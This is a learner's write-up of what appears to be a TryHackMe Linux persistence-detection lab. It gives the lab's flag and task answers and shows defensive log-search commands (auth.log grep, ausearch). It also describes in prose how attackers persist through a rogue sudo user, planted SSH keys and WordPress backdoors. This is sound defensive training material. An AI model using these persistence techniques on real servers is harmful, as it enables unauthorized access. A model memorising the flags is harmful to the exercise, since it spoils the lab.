<img width="485" height="273" alt="Reverse shell P persistence tsk 2c" src="https://github.com/user-attachments/assets/386d14f3-c628-4072-8d18-2843a1f3832f" />

To get the  flag i runa the _**usr/sbin/phoenix**_ and input the path  when requested to be **/var/spool/cron/crontabs/root** and the flag wa revealed to be **THM{ressurect_on_reboot!}** as shown in the screenshot below:

<img width="477" height="98" alt="Reverse shell P persistence tsk 2d" src="https://github.com/user-attachments/assets/cfa3e026-44bd-46ea-a711-08d4f78d29f3" />

Task above  talk about how the attacker can escape reboot duri g initial access, how about if attacker want to return to its victim server without droping malware. This al depend on how the attacker break in, in the first place.

IF SSH is exposed, attacker can break in, create new user and add it i to the priviledge group the use it for Persistence logging, this can be tracked by **_cat /var/log/auth.log | grep -E 'useradd|usermod_**'  and usearch for  for the process id.

Another mean of persistence is to Backdoor the  SSH key of ojne of the user   and use then for future logging insted of password.This technique is difficult for IT to spot as malicious keys can blend in with legitimate ones .Authorisatiob key are store in the ~/.ssh/authorized_keys. The bet way to investigate this is to  monitor changes to these files using auditd _**(ausearch -i -f /.ssh/authorized_keys)**_

**Application Persistence:**: Threat actor can make used of breach admin accaount of a worlpreess website, attacke will use that accaount to run a command through the backdoor. - no cron jobs or SSH keys required! Moreover, because the persistence lives in the application layer, auditd and system logs often never see it.

**### ACCOUNT PERSISTENCE PRACTICAL TASK**

**Now, detect two more persistence methods on the VM: Backdoored user and SSH key.
You can use auditd (ausearch -i) and authentication logs to answer the questions.**

**TASK 1:  Which user was created and added to the sudo group?**

For this task, since i  make use of the  command to read the auth.log where sh auntentication log ws store with the command **_cat /var/log/auth.log | grep -E 'useradd|usermod'_** which reveal the user added to priviledge group to be **_koichi_** as shown in the screenshot below:

<img width="466" height="80" alt="app persistenc task 1" src="https://github.com/user-attachments/assets/99ea152f-41bb-4d69-8486-cd48b7b95f6d" />

**TASK 2: Which file was changed to allow SSH key persistence?**

For this task, i made use of the auditd command **_ausearch -i -if /.ssh/authorized_keys_** which reveal the file path to be **_/root/.ssh/authorized_keys_**

